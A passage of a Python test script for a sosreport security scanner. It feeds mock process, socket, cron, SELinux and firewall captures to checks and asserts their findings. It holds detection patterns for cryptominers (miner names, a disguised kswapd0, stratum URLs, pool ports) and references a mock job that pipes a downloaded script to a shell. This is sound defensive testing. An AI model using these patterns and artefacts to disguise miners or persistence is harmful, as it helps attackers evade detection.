    check("6. P2: the miners' own program names (t-rex, lolMiner, SRBMiner-MULTI), a name mining malware runs under (kswapd0 - not the kernel's [kswapd0]), every stratum scheme XMRig and ethminer accept, "
          "XMRig's --donate-level; a name or an argument that only resembles one is not listed, and no argument is printed",
          names(N2) == ["t-rex", "srbminer-multi", "kswapd0", "example-a", "example-b", "example-c", "example-d", "lolminer"] and SECRET not in json.dumps(N2)
          and all(sec_persistence.RE_STRATUM.search(u) for u in ("stratum+tcp://a", "stratum+ssl://a", "stratum1+tcp://a", "stratum3+tls12://a", "stratum+udp://a", "stratumss://a"))
          and not any(sec_persistence.RE_STRATUM.search(u) for u in ("stratum://a", "substratum+tcp://a", "stratum+tcp:/a", "stratum4+tcp://a")), names(N2))
    pub = network_connections.is_public
    check("6. a public address: everything but this host, the private networks (RFC 1918, RFC 4193), link-local, carrier-grade NAT, multicast - the documentation ranges count as public (a made-up report has no other)",
          all(pub(a) for a in ("192.0.2.1", "198.51.100.77", "203.0.113.140", "2001:db8::99", "::ffff:203.0.113.5"))
          and not any(pub(a) for a in ("10.0.0.20", "172.16.5.5", "172.31.255.1", "192.168.1.1", "127.0.0.1", "169.254.1.1", "100.64.0.1", "224.0.0.1", "0.0.0.0", "::1", "::", "fe80::1%eth0", "fd00::1", "::ffff:10.0.0.1", "*", "", "pool.example.net"))
          and pub("172.32.0.1") and pub("100.128.0.1"))
    ps_load = PSH + ("root 2 99.0 0.0 0 0 ? R Oct10 900:00 [kworker/0:1]\n"
                     f"svc 10 150.0 1.0 1000 500 ? Sl Oct10 600:00 /data/app/bin/example-crunch --key {SECRET}\n"
                     "svc 11 95.0 1.0 1000 500 ? Sl Oct10 300:00 /usr/bin/example-db --port 5432\n"
                     "svc 12 99.0 1.0 1000 500 ? R 14:00 0:20 /data/app/bin/example-cc1 -O2\n"
                     "svc 13 90.0 1.0 1000 500 ? R Oct10 100:00 example-bare --x\n"
                     "svc 14 85.0 1.0 1000 500 ? R Oct10 1-02:03:04 ./example-local\n"
                     "svc 15 88.0 1.0 1000 500 ? - Oct10 - /opt/example/example-tool\n"
                     "svc - 44.0 - - - - Rl Oct10 30:00 -\n"
                     "svc - 44.0 - - - - Rl Oct10 40:00 -\n"
                     "svc 16 92.0 1.0 1000 500 ? R Oct10 200:00 /data/pkg/bin/example-owned\n"
                     "svc 17 91.0 1.0 1000 500 ? R Oct10 200:00 /usr/bin/example-unasked\n"
                     "svc 18 79.9 1.0 1000 500 ? R Oct10 200:00 /data/app/bin/example-below\n")
    pkg_map = json.dumps({"15": {"path": "/opt/example/example-tool", "package": ["file /opt/example/example-tool is not owned by any package"]},
                          "16": {"path": "/data/pkg/bin/example-owned", "package": ["example-owned: /data/pkg/bin/example-owned"]},
                          "17": {"path": "/usr/bin/example-unasked", "package": "unknown"}, "11": {"path": "/usr/bin/example-db", "package": ["example-db-1.0-1.el9.x86_64"]},
                          "10": {"path": "/somewhere/else", "package": ["other-1.0"]}, "x": 7})
    SSH = "Netid State      Recv-Q Send-Q                Local Address:Port                Peer Address:Port Process\n"
    sock = lambda state, local, peer, proc=None: f"tcp   {state:<10} 0      0      {local:>28} {peer:<24}" + (f' users:(("{proc[0]}",pid={proc[1]},fd=3))' if proc else "") + "\n"   # noqa: E731
    ss_pool = SSH + "".join([
        sock("LISTEN", "0.0.0.0:8080", "0.0.0.0:*", ("example-db", 11)), sock("LISTEN", "0.0.0.0:5555", "0.0.0.0:*", ("example-db", 11)),
        sock("ESTAB", "192.0.2.10:40001", "203.0.113.5:14444", ("example-crunch", 10)), sock("SYN-SENT", "192.0.2.10:40002", "203.0.113.6:7777", ("example-crunch", 10)),
        sock("ESTAB", "192.0.2.10:40003", "203.0.113.7:3333", ("example-db", 11)), sock("ESTAB", "192.0.2.10:40004", "203.0.113.8:4444", ("example-db", 11)),
        sock("ESTAB", "192.0.2.10:40005", "10.1.2.3:4444", ("example-crunch", 10)), sock("ESTAB", "192.0.2.10:40006", "192.168.7.7:3333", ("example-crunch", 10)),
        sock("ESTAB", "127.0.0.1:40007", "127.0.0.1:3333", ("example-crunch", 10)), sock("ESTAB", "192.0.2.10:8080", "203.0.113.9:3333", ("example-db", 11)),
        sock("ESTAB", "192.0.2.10:40008", "203.0.113.5:443", ("example-crunch", 10)), sock("TIME-WAIT", "192.0.2.10:40009", "203.0.113.5:14444"),
        sock("ESTAB", "[2001:db8::10]:40010", "[2001:db8::99]:45700", ("example-bare", 13)), sock("ESTAB", "192.0.2.10:40011", "203.0.113.5:14444", ("example-crunch", 10))])
    full = fresh("pool", {"sos_commands/process/ps_auxwwwm": ps_load, "sos_commands/process/pids_to_packages.json": pkg_map, "sos_commands/networking/ss_-peaonmi": ss_pool})
    MP = by_id(sec_persistence.evaluate(full))
    w14 = [i["what"] for i in MP["P14"]["items"]]
    check("6. P14: outgoing, to a public address, on a pool's port - Medium for a port little else uses held by a program from no package; a shared port only for such a program (a connection being made counts); "
          "a packaged program or one of unknown origin on a pool's own port is listed (Low on its own); a peer is listed once",
          names(MP["P14"]) == ["example-crunch", "example-crunch", "example-db", "example-bare"] and MP["P14"]["severity"] == "Medium" and MP["P14"]["total"] == 4
          and w14[0] == "is connected to 203.0.113.5:14444, a port mining pools use (pid 10); its program is not from a package: /data/app/bin/example-crunch is outside the package directories"
          and w14[1] == "is connecting to 203.0.113.6:7777, a port mining pools and ordinary software use (pid 10); its program is not from a package: /data/app/bin/example-crunch is outside the package directories"
          and w14[2] == "is connected to 203.0.113.7:3333, a port mining pools use (pid 11); its program is from a package (example-db-1.0-1.el9.x86_64)"
          and w14[3] == "is connected to 2001:db8::99:45700, a port mining pools use (pid 13); where its program comes from is not known", w14)
    check("6. P14 never lists a listening socket, an incoming connection (the local port is one this host listens on), a private or loopback peer, a port that is no pool's, a closed socket - and prints no argument",
          not any(x in " ".join(w14) for x in ("203.0.113.8", "10.1.2.3", "192.168.7.7", "127.0.0.1", "203.0.113.9", ":443", ":5555", ":8080")) and SECRET not in json.dumps(MP["P14"]) and "--key" not in json.dumps(MP["P14"])
          and MP["P14"]["note"] == "read from sos_commands/networking/ss_-peaonmi; on such a port and not listed: 1 to a port ordinary software uses too, from a program that is packaged or not known, 3 to a private address", MP["P14"]["note"])
    low = by_id(sec_persistence.evaluate(fresh("poollow", {"sos_commands/networking/ss_-peaonmi": SSH + sock("ESTAB", "192.0.2.10:40001", "203.0.113.5:3333") + sock("ESTAB", "192.0.2.10:40002", "203.0.113.5:5555")})))
    check("6. P14 on a socket listing that names no process and without a process listing: the pool's own port is listed, Low, and the note says no program could be placed; P15 is not judged and names the ps captures",
          low["P14"]["severity"] == "Low" and names(low["P14"]) == ["a process ss does not name"] and low["P14"]["note"].endswith("; no process listing, so no program could be placed")
          and low["P15"]["verdict"] == "missing" and low["P15"]["what"] == "No process listing in this sosreport" and "sos_commands/process/ps_auxwwwm" in low["P15"]["looked"], (low["P14"], low["P15"]))
    ns = ("Active Internet connections (servers and established)\nProto Recv-Q Send-Q Local Address           Foreign Address         State       User       Inode      PID/Program name     Timer\n"
          "tcp        0      0 192.0.2.10:40001        203.0.113.5:14444       ESTABLISHED 990        20001      10/example-crunch    off (0.00/0/0)\n"
          "tcp        0      0 192.0.2.10:40002        172.16.9.9:14444        ESTABLISHED 990        20002      10/example-crunch    off (0.00/0/0)\n")
    NS = by_id(sec_persistence.evaluate(fresh("poolnetstat", {"sos_commands/process/ps_auxwwwm": ps_load, "sos_commands/networking/netstat_-W_-neopa": ns})))["P14"]
    only_ps = by_id(sec_persistence.evaluate(fresh("poolnone", {"sos_commands/process/ps_auxwwwm": ps_load})))
    check("6. P14 reads netstat when ss is not there; without any socket listing it is not judged - never a pass - and names the captures it looked for",
          NS["severity"] == "Medium" and names(NS) == ["example-crunch"] and NS["note"].startswith("read from sos_commands/networking/netstat_-W_-neopa") and "1 to a private address" in NS["note"]
          and only_ps["P14"]["verdict"] == "missing" and only_ps["P14"]["what"] == "No socket listing in this sosreport" and only_ps["P14"]["looked"] == network_connections.LOOKED and only_ps["P15"]["verdict"] == "violation", (NS, only_ps["P14"]))
    w15 = {i["name"]: i["what"] for i in MP["P15"]["items"]}
    check("6. P15: a program from no package at 80 % of a CPU or more - by its path, by a relative path, by sos's map for a path under /opt (the CPU time of `ps m` comes from the threads); "
          "not a kernel thread, a packaged program (the path, rpm's or dpkg's answer in the map), a burst under five minutes, a bare name, 79.9 %",
          list(w15) == ["/data/app/bin/example-crunch", "./example-local", "/opt/example/example-tool"] and MP["P15"]["severity"] == "Low"
          and w15["/data/app/bin/example-crunch"] == "150 % of a CPU on average since it started, 10 h 0 min of CPU time; /data/app/bin/example-crunch is outside the package directories (pid 10, user svc)"
          and w15["./example-local"] == "85 % of a CPU on average since it started, 26 h 3 min of CPU time; it was started by a relative path (./example-local) (pid 14, user svc)"
          and w15["/opt/example/example-tool"] == "88 % of a CPU on average since it started, 1 h 10 min of CPU time; no package owns /opt/example/example-tool (pid 15, user svc)"
          and MP["P15"]["note"].endswith("at that load and not listed: 3 from a package, 1 shown without a path (where it comes from is not known), 1 with less than 5 minutes of CPU time") and SECRET not in json.dumps(MP["P15"]), MP["P15"])
    check("6. ps's TIME in every form it prints: minutes and seconds, hours, days; none at all is not a number",
          [sec_persistence.cpu_seconds({"TIME": t}) for t in ("0:04", "2658:51", "01:02:03", "1-02:03:04", "-", "", "x:y")] == [4, 159531, 3723, 93784, None, None, None])
    nocpu = by_id(sec_persistence.evaluate(fresh("nocpu", {"sos_commands/process/ps_auxwwwm": "USER PID COMMAND\nsvc 10 /data/app/bin/example-crunch\n"})))["P15"]
    badmap = by_id(sec_persistence.evaluate(fresh("badmap", {"sos_commands/process/ps_auxwwwm": ps_load, "sos_commands/process/pids_to_packages.json": "Package manager not configured for path queries"})))["P15"]
    check("6. P15 on a process listing without a %CPU column is not judged (the capture is named); a map that is not JSON (sos writes a sentence when it cannot ask) leaves the paths to decide",
          nocpu["verdict"] == "missing" and nocpu["looked"] == ["sos_commands/process/ps_auxwwwm"] and "no %CPU column" in nocpu["reason"]
          and names(badmap) == ["/data/app/bin/example-crunch", "./example-local", "/data/pkg/bin/example-owned"], (nocpu, names(badmap)))

    print("selinux and audit")
    dis = by_id(sec_selinux.evaluate(fresh("sedis", {"sos_commands/selinux/sestatus": "SELinux status:                 disabled\n", "etc/selinux/config": "SELINUX=disabled\n"})))["A1"]
    cfg = by_id(sec_selinux.evaluate(fresh("secfg", {"sos_commands/selinux/sestatus": "SELinux status:                 enabled\nCurrent mode:                   enforcing\nMode from config file:          permissive\n"})))["A1"]
    only = by_id(sec_selinux.evaluate(fresh("seonly", {"etc/selinux/config": "SELINUX=enforcing\nSELINUXTYPE=targeted\n"})))["A1"]
    check("7. SELinux disabled is High (one item); enforcing now but permissive in the configuration is Medium; the configuration alone passes and says the running mode is not known",
          dis["severity"] == "High" and len(dis["items"]) == 1 and cfg["verdict"] == "violation" and cfg["severity"] == "Medium" and names(cfg) == ["SELINUX=permissive"] and only["verdict"] == "pass" and "not known" in only["note"], (dis, cfg, only))
    aus = fresh("ausearch", {"sos_commands/auditd/ausearch_-i_--input-logs_-m_avc_user_avc_fanotify_-ts_today":
                             "----\ntype=AVC msg=audit(10/12/2026 10:02:17.412:9001) : avc:  denied  { read } for  pid=2305 comm=httpd name=shadow dev=\"dm-1\" ino=7 scontext=system_u:system_r:httpd_t:s0 tcontext=system_u:object_r:shadow_t:s0 tclass=file permissive=0\n"})
    AU = by_id(sec_selinux.evaluate(aus))
    check("7. without the audit log sos's ausearch capture answers the denials only: the other audit checks are not judged",
          names(AU["A2"]) == ["httpd_t"] and "{ read } on a file" in AU["A2"]["items"][0]["what"] and all(AU[c]["verdict"] == "missing" for c in ("A5", "A6", "A7", "A8")), {k: v["verdict"] for k, v in AU.items()})
    stopped = by_id(sec_selinux.evaluate(fresh("auditoff", {"sos_commands/auditd/auditctl_-s": "enabled 1\nfailure 1\npid 0\n", "sos_commands/auditd/auditctl_-l": "No rules\n"})))
    check("7. auditd not running (pid 0) and no rules loaded", names(stopped["A3"]) == ["auditd"] and stopped["A4"]["verdict"] == "violation" and "no rules are loaded" in stopped["A4"]["items"][0]["what"], (stopped["A3"], stopped["A4"]))

    print("firewall")
    nofw = by_id(sec_firewall.evaluate(fresh("nofw", {"sos_commands/firewalld/firewall-cmd_--state": "not running\n", "sos_commands/firewall_tables/nft_-a_list_ruleset": "",
                                                       "sos_commands/firewall_tables/iptables_-vnxL": "Chain INPUT (policy ACCEPT 120 packets, 9000 bytes)\n    pkts      bytes target     prot opt in     out     source               destination\n\nChain FORWARD (policy ACCEPT 0 packets, 0 bytes)\n"})))
    check("8. firewalld not running and no rule at all: F1 is a violation and F2 does not apply", nofw["F1"]["verdict"] == "violation" and nofw["F2"]["verdict"] == "na" and "F1" in nofw["F2"]["note"], (nofw["F1"], nofw["F2"]))
    nft = "table inet filter {\n\tchain input {\n\t\ttype filter hook input priority filter; policy accept;\n\t\tiifname \"lo\" accept\n\t}\n\tchain forward {\n\t\ttype filter hook forward priority filter; policy drop;\n\t}\n}\n"
    acc = by_id(sec_firewall.evaluate(fresh("nftacc", {"sos_commands/firewall_tables/nft_-a_list_ruleset": nft})))
    drp = by_id(sec_firewall.evaluate(fresh("nftdrop", {"sos_commands/firewall_tables/nft_-a_list_ruleset": nft.replace('iifname "lo" accept', 'iifname "lo" accept\n\t\ttcp dport 22 accept\n\t\tdrop')})))
    check("8. nftables alone: an input chain with the policy accept and no drop is F2; the same chain ending in a drop passes; the forward chain is not judged",
          acc["F1"]["verdict"] == "pass" and names(acc["F2"]) == ["input"] and drp["F2"]["verdict"] == "pass", (acc["F1"], acc["F2"], drp["F2"]))
    ipt = by_id(sec_firewall.evaluate(fresh("iptdrop", {"sos_commands/firewall_tables/iptables_-vnxL": "Chain INPUT (policy DROP 4 packets, 240 bytes)\n    pkts      bytes target     prot opt in     out     source               destination\n"
                                                                                                    "     100     9000 ACCEPT     tcp  --  *      *       0.0.0.0/0            0.0.0.0/0            tcp dpt:22\n"})))
    check("8. iptables with the policy DROP: a firewall is active and it does not accept everything", ipt["F1"]["verdict"] == "pass" and ipt["F2"]["verdict"] == "pass", (ipt["F1"], ipt["F2"]))
    check("8. a report without a socket listing, sysctl or interface listing leaves F4-F6 not judged", all(ipt[c]["verdict"] == "missing" for c in ("F4", "F5", "F6")))

    print("no secret")
    SECRET, C2_ADDR = mock_sos_security.PLANTED_SECRET, mock_sos_security.C2
    c = client()
    blob = json.dumps([sec_checks.evaluate(planted), sec_checks.parse(planted), sec_checks.findings(planted), security.parse(planted)])
    check("9. the planted password-looking value (in a process's arguments, a cron job and a URL) is in the mock and in no result, object or finding",
          SECRET in open(os.path.join(planted, "sos_commands/process/ps_auxwwwm")).read() and SECRET in open(os.path.join(planted, "sos_commands/cron/root_crontab")).read() and SECRET not in blob)
    pages = {}
    for key in PAGES:
        code, body = post(c, "/load_tab", planted, "security", key)
        pages[key] = body.get("html", "") if code == 200 else ""
    code, body = post(c, "/load_tab", planted, "security")
    pages["security"] = body.get("html", "") if code == 200 else ""
    check("9. ... and in no rendered page", all(pages.values()) and all(SECRET not in h for h in pages.values()), [k for k, h in pages.items() if not h or SECRET in h])
    ai = [post(c, "/get_tab_data", planted, "security", key) for key in PAGES] + [post(c, "/get_tab_data", planted, "security")]
    check("9. ... nor in what the AI context reads (/get_tab_data)", all(code == 200 for code, _b in ai) and SECRET not in json.dumps([b for _c, b in ai]), [code for code, _b in ai])
    hashed = fresh("hash", {"etc/passwd": "root:x:0:0::/root:/bin/bash\nlegacy:$6$madeupsalt$MADEUPHASHVALUE0123456789:1005:1005::/srv/legacy:/bin/bash\n"})
    H = sec_logins.evaluate(hashed)
    check("9. a password hash stored in /etc/passwd: the account is named, the hash is nowhere", names(by_id(H)["L8"]) == ["legacy"] and "MADEUPHASH" not in json.dumps(H) and "madeupsalt" not in json.dumps(sec_logins.parse(hashed)), by_id(H)["L8"])

    print("cost")
    sc._SCANS.clear()
    sec_ssh.evaluate(planted)
    sec_firewall.evaluate(planted)
    check("10. SSH & Authentication and Firewall & Exposure read no log", not sc._SCANS, list(sc._SCANS))
    sec_logins.evaluate(planted)
    kinds_after_logins = sorted(k[0] for k in sc._SCANS)
    check("10. Logins & Accounts scans the authentication log, and the logs its checks with a second source read: the audit log (L6), the mail log and the web access logs (L14) - each once",
          kinds_after_logins == ["audit", "auth", "mail", "weblog"], kinds_after_logins)
    first = dict(sc._SCANS)
    sec_checks.evaluate(planted)
    security.parse(planted)
    check("10. Security Checks and the group page reuse those scans and add lsof's: each file is scanned once",
          sorted(k[0] for k in sc._SCANS) == ["audit", "auth", "lsof-txt", "mail", "weblog"] and all(sc._SCANS[k] is v for k, v in first.items()), sorted(k[0] for k in sc._SCANS))
    with open(os.path.join(planted, "var/log/secure"), "a") as fh:
        fh.write("Oct 12 09:00:00 web-01 sshd[1]: Accepted password for root from 192.0.2.200 port 1 ssh2\n")
    again = by_id(sec_logins.evaluate(planted))
    check("10. a log that changed is scanned again: the new line is seen", "root from 192.0.2.200" in names(again["L3"]) and len([k for k in sc._SCANS if k[0] == "auth"]) == 2, names(again["L3"]))
    mock_sosreport.build(planted)

    print("the pages")
    reg = lv.PARSERS["sosreport"]["security"]
    jsx = open(os.path.join(REPO, "src", "components", "DiagnosticsPage.jsx")).read()
    check("11. Security is a group of the sosreport with the nine pages in order and Tracked Issues after them, each on its own parser, with an icon the sidebar maps",
          reg["module"] == "parsers.sosreport.security" and list(reg["sub_tabs"]) == list(PAGES) + ["sec_tracked"] and all(v["module"] == f"parsers.sosreport.{k}" for k, v in reg["sub_tabs"].items())
          and all(f"'{v['icon']}'" in jsx for v in list(reg["sub_tabs"].values()) + [reg]) and len({v["icon"] for v in reg["sub_tabs"].values()}) == 10, list(reg["sub_tabs"]))
    tpl = lambda k: open(os.path.join(BACKEND, "templates", "tabs", f"sosreport_{k}.html")).read()   # noqa: E731
    check("11. each page's template is the two lines over the shared kinds page; the group page has no style or script of its own",
          all(tpl(k).endswith('{% import "tabs/_kinds.html" as kinds %}\n{{ kinds.page(data, findings) }}\n') and not re.search(r"<style|<script|style=", tpl(k)) for k in PAGES)
          and not re.search(r"<style|<script|style=|innerHTML|#[0-9a-fA-F]{6}\b", tpl("security")) and "ui-grid ui-grid-4" in tpl("security") and "ui.findings(" in tpl("security") and "ui.note(" not in tpl("security"))
    check("11. no security parser carries markup", all(not re.search(r"<(div|span|table|button)\b", open(os.path.join(BACKEND, "parsers", "sosreport", f)).read()) for f in os.listdir(os.path.join(BACKEND, "parsers", "sosreport")) if f.startswith(("sec_", "_seccheck", "security"))))
    h = pages["sec_logins"]
    check("11. Logins & Accounts renders on the shared page: the Findings strip with a line per violation and what a sosreport cannot show, the list's description with the Reference column and the two selects",
          'id="kindListPanel"' in h and "L2 Successful login after repeated failures from the same address: 2 found" in h and "A sosreport cannot show: memory contents" in h
          and '"label": "Reference"' in h and 'data-kind-facet="severity"' in h and 'data-kind-facet="result"' in h and "Only violations" in h)
    row = sec_logins.parse(planted)[""]["L2"]
    check("11. a row: the source Jacarium, the short reference in its column, the whole reference in the hover text and the detail, the remediation, what was found",
          row["_row"]["source"] == "Jacarium" and row["_row"]["reference"] == "T1110, T1078" and "Based on MITRE ATT&CK T1110 (Brute Force); MITRE ATT&CK T1078 (Valid Accounts)." in row["_state"]["why"] and row["_state"]["kind"] == "bad"
          and dict((k, v) for k, v in row["_detail"]["summary"])["Based on"] == {"list": ["MITRE ATT&CK T1110 (Brute Force)", "MITRE ATT&CK T1078 (Valid Accounts)"]} and dict((k, v) for k, v in row["_detail"]["summary"])["Remediation"].startswith("Treat the account as compromised")
          and row["_detail"]["tables"][0]["title"] == "Found" and [x["text"] for x in row["_detail"]["tables"][0]["head"]] == ["Kind", "Name", "What", "Read from", "Logs"], row["_row"])
    f2 = next(f for f in sec_logins.findings(planted) if f["title"].startswith("L2 "))
    check("11. its Findings line: BAD, the severity, the source with the reference, the names, a link to the page searched for the check",
          f2["severity"] == "bad" and f2["detail"].startswith("High, Jacarium (T1110, T1078): svcuser from 203.0.113.99") and f2["link"] == {"tab": "security", "sub_tab": "sec_logins", "query": "L2"}
          and f2["hint"] == "L2 \u00b7 Jacarium check: Successful login after repeated failures from the same address (MITRE ATT&CK T1110 (Brute Force); MITRE ATT&CK T1078 (Valid Accounts))", f2)
    allp = sec_checks.parse(planted)
    check("11. Security Checks lists every check once with the page that shows it and a button to it", len(allp[""]) == 79 and allp[""]["F4"]["_row"]["area"] == "Firewall & Exposure" and allp["_page"]["columns"][0]["label"] == "Shown on"
          and allp[""]["F4"]["_detail"]["actions"][0] == {"label": "Open Firewall & Exposure", "tab": "security", "sub_tab": "sec_firewall", "query": "F4", "title": "Security > Firewall & Exposure, searched for F4"}
          and (allp[""]["F4"]["_detail"]["actions"][1]["sub_tab"], allp[""]["F4"]["_detail"]["actions"][1]["query"]) == ("network_connections", "filters=state=LISTEN"), allp[""]["F4"]["_detail"]["actions"])
    gp = security.parse(planted)
    hg = pages["security"]
    check("11. the group page: the counts on the shared status cards, a card per page with its badge (and the Tracked Issues card), the Findings of every page named after it, what a sosreport cannot show said once - in the Findings, with no second note under the cards",
          gp["checks"]["violation"] == 77 and gp["checks"]["pass"] == 2 and gp["checks"]["missing"] == 0 and [a["badge"] for a in gp["areas"]] == ["bad", "bad", "bad", "bad", "bad", "bad", "warn", "warn"]
          and 'id="sosSecuritySummary"' in hg and "77 of 79" in hg and hg.count('data-card="sec_') == 9 and 'data-card="sec_tracked"' in hg and any(f["title"].startswith("Scheduled Jobs: J1 ") for f in gp["findings"]) and any(f["title"].startswith("Logins & Accounts: L2 ") for f in gp["findings"])
          and sum(1 for f in gp["findings"] if f["title"].startswith("A sosreport cannot show")) == 1 and hg.count("A sosreport cannot show: memory contents") == 1 and "limits" not in gp and "ui-note" not in hg, (gp["checks"], [a["badge"] for a in gp["areas"]]))
    pp = sec_persistence.parse(planted)[""]
    check("11. P14's buttons: Network > Connections (the established sockets) and System > Processes; its row and detail carry the source and the reference",
          [(a["label"], a["sub_tab"], a["query"]) for a in pp["P14"]["_detail"]["actions"]] == [("Open connections", "network_connections", "filters=state=ESTABLISHED"), ("Open processes", "processes", "")]
          and [a["label"] for a in pp["P15"]["_detail"]["actions"]] == ["Open processes"] and pp["P14"]["_row"]["source"] == "Jacarium" and pp["P14"]["_row"]["reference"] == "T1496.001"
          and pp["P14"]["_state"]["kind"] == "warn" and pp["P15"]["_state"]["kind"] == "info" and list(pp)[-4:] == ["P14", "P15", "P16", "P17"], pp["P14"]["_detail"]["actions"])
    gq = security.parse(quiet)
    code, body = post(c, "/load_tab", quiet, "security")
    check("11. the quiet group page: no BAD or WARN card; a page whose every check passed is GOOD, the pages with a check that could not be judged (rpm -Va was not collected) are NO DATA - not GOOD - and still say '1 not judged'",
          [a["badge"] for a in gq["areas"]] == ["good", "good", "muted", "muted", "good", "good", "good", "good"] and gq["areas"][2]["counts"]["missing"] == 1 and "15 passed, 1 not judged" in body["html"] and "14 passed" in body["html"] and "7 passed, 1 not judged, 2 not applicable" in body["html"] and code == 200 and "ui-badge-bad" not in body["html"] and "ui-badge-warn" not in body["html"], [a["badge"] for a in gq["areas"]])
    code, body = post(c, "/load_tab", empty, "security", "sec_ssh")
    check("11. a page over the empty report renders: the strip says once that nothing was judged and names the files; no row, no GOOD",
          code == 200 and "Nothing the 14 security checks read is in this sosreport: none judged" in body["html"] and "sos_commands/ssh/sshd_-T" in body["html"] and '"result": "Not in this sosreport"' not in body["html"] and "ui-finding-good" not in body["html"], code)
    one = fresh("one11", {"etc/ssh/sshd_config": "PermitRootLogin no\nPasswordAuthentication no\n"})
    code, body = post(c, "/load_tab", one, "security", "sec_ssh")
    check("11. a page over a report with one of its inputs: the checks that input answers are judged, the others are rows that read 'Not in this sosreport', the strip names each missing input and the checks it leaves unjudged",
          code == 200 and '"result": "Pass"' in body["html"] and '"result": "Not in this sosreport"' in body["html"] and re.search(r"No [^<]* in this sosreport: S8[^<]* not judged", body["html"]) is not None, code)
    print("scheduled jobs")
    JP = sec_jobs.parse(planted)
    rows = JP[""]
    cell = lambda key: rows[key]["_row"]   # noqa: E731
    O = sec_jobs.ORIGINS
    sources = {o["_row"]["source"] for o in rows.values()}
    check("12. a row per job of every place one is scheduled: the system crontab, cron.d, the hourly / daily / weekly scripts, anacron, the users' crontabs, a job only the cron log knows, at's queue, "
          "the timers of /usr/lib, /etc, /etc/systemd/user, /usr/lib/systemd/user and a transient one - and who may use cron and at",
          len(rows) == 31 and sources == {"System crontab (/etc/crontab)", "cron.d (/etc/cron.d)", "cron.hourly script (/etc/cron.hourly)", "cron.daily script (/etc/cron.daily)", "cron.weekly script (/etc/cron.weekly)",
                                          "anacron (/etc/anacrontab)", "User crontab (/var/spool/cron)", "Cron log only (in no collected table)", "at queue a", O["vendor"], O["local"], O["transient"], O["user-vendor"], O["user-local"],
                                          "cron.allow / cron.deny", "at.allow / at.deny"}, (len(rows), sorted(sources)))
    check("12. a cron row: who it runs as, the schedule, the program without its arguments, the file, the last run from the cron log; a user's crontab runs as its owner; anacron's period and delay",
          cell("etc/cron.d/example-report:1") == {"source": "cron.d (/etc/cron.d)", "user": "svcuser", "schedule": "30 2 * * *", "next": "", "last": "Oct 12 02:30:01", "program": "/usr/libexec/example-report", "file": "etc/cron.d/example-report", "checks": ""}
          and cell("var/spool/cron/user:3")["user"] == "user" and cell("var/spool/cron/user:3")["program"] == "/home/user/bin/example-sync" and cell("etc/cron.d/0hourly:3")["program"] == "run-parts /etc/cron.hourly"
          and cell("etc/anacrontab:10")["schedule"] == "every 7 days, 25 min after anacron starts (cron.weekly)" and cell("etc/anacrontab:11")["schedule"].startswith("@monthly, 45 min") and cell("etc/anacrontab:9")["last"] == "Oct 12 03:22:01"
          and cell("etc/cron.daily/logrotate")["schedule"] == "daily (run-parts)" and cell("etc/cron.daily/logrotate")["last"] == "Oct 12 03:22:01" and rows["etc/cron.d/0hourly:3"]["status"]["runsLogged"] == 14, cell("etc/cron.d/example-report:1"))
    check("12. a timer row: the schedule of its unit, the next and the last run of systemctl list-timers --all, the program its service starts and the user of that service",
          cell("example-backup.timer") == {"source": O["vendor"], "user": "root", "schedule": "OnCalendar=*-*-* 02:00:00", "next": "Tue 2026-10-13 02:00:00 UTC", "last": "Mon 2026-10-12 02:00:00 UTC", "program": "/usr/libexec/example-backup",
                                           "file": "usr/lib/systemd/system/example-backup.timer", "checks": "J10"}
          and cell("example-sync.timer")["user"] == "svcuser" and cell("example-orphan.timer")["next"] == "" and cell("user/example-notes.timer")["user"] == "the user who enables it", cell("example-backup.timer"))
    check("12. root's crontab is read once: from the spool, not again from `crontab -l -u root`; without the spool the capture is read",
          "var/spool/cron/root:1" in rows and not any(k.startswith("sos_commands/cron/root_crontab") for k in rows)
          and "sos_commands/cron/root_crontab:1" in sec_jobs.parse(fresh("rootonly", {"sos_commands/cron/root_crontab": "*/5 * * * * /usr/local/bin/example-check\n"}))[""])
    JR = by_id(sec_jobs.evaluate(planted))
    check("12. J1, the suspicious job, for every source: cron.d, a periodic script, root's crontab, the job only the log knows, the service of a local timer and of a transient one (read from systemctl show) - and not the benign ones",
          set(names(JR["J1"])) == {"etc/cron.d/sysupdate:1", "etc/cron.d/sysupdate:2", "etc/cron.hourly/0anacron-helper", "var/spool/cron/root:1", "var/spool/cron/root:2", "var/log/cron#1", "cache-refresh.timer", "run-r7c21a9d04e.timer"}
          and any(i["name"] == "run-r7c21a9d04e.timer" and "runs /var/tmp/.cache/sysupdate from a temporary directory" in i["what"] for i in JR["J1"]["items"])
          and any(i["name"] == "var/log/cron#1" and "downloads a script and pipes it to a shell" in i["what"] for i in JR["J1"]["items"]), names(JR["J1"]))
    check("12. J2-J4: the crontab of the web server's account; root's job that runs from the deploy account's home; the two at jobs with their owners",
          names(JR["J2"]) == ["apache"] and "system account (UID 48)" in JR["J2"]["items"][0]["what"] and names(JR["J3"]) == ["etc/cron.d/example-deploy:2"] and "/srv/deploy/bin/release.sh" in JR["J3"]["items"][0]["what"]
          and names(JR["J4"]) == ["at job 3", "at job 7"] and "queued for apache, once, Tue Oct 13 02:30:00 2026" in JR["J4"]["items"][1]["what"], (JR["J2"]["items"], JR["J3"]["items"], JR["J4"]["items"]))
    check("12. J5-J8: cron.deny and at.deny without an allow file; the timer whose service does not exist; the timers no package ships (local, transient, /etc/systemd/user), Info",
          names(JR["J5"]) == ["cron access"] and "no /etc/cron.allow" in JR["J5"]["items"][0]["what"] and names(JR["J6"]) == ["at access"] and names(JR["J7"]) == ["example-orphan.timer"]
          and set(names(JR["J8"])) == {"cache-refresh.timer", "example-orphan.timer", "example-sync.timer", "run-r7c21a9d04e.timer", "user/example-notes.timer"} and JR["J8"]["severity"] == "Info", (names(JR["J7"]), names(JR["J8"])))
    check("12. J9, J10: rpm -Va on the job files (a changed script raises it to Medium; a changed program is P11's, not this check's); the unit of a timer that everyone can write, from the listing of /lib/systemd",
          names(JR["J9"]) == ["/etc/anacrontab", "/etc/cron.daily/logrotate"] and JR["J9"]["severity"] == "Medium" and "a configuration file" in JR["J9"]["items"][0]["what"]
          and names(JR["J10"]) == ["/lib/systemd/system/example-backup.service"] and "writable by the group root and everyone (-rw-rw-rw-)" in JR["J10"]["items"][0]["what"], (JR["J9"]["items"], JR["J10"]["items"]))
    pg = JP["_page"]
    check("12. the page is the shared kinds page: the columns, the Kind, Result and Check selects (the checks that fired, each with its hover text), no namespaces",
          [c["label"] for c in pg["columns"]] == ["Source", "Runs as", "Schedule", "Next run", "Last run", "Program", "Read from", "Checks"] and pg["name"] == "Job" and pg["state"] == "Result" and not pg["namespaced"]
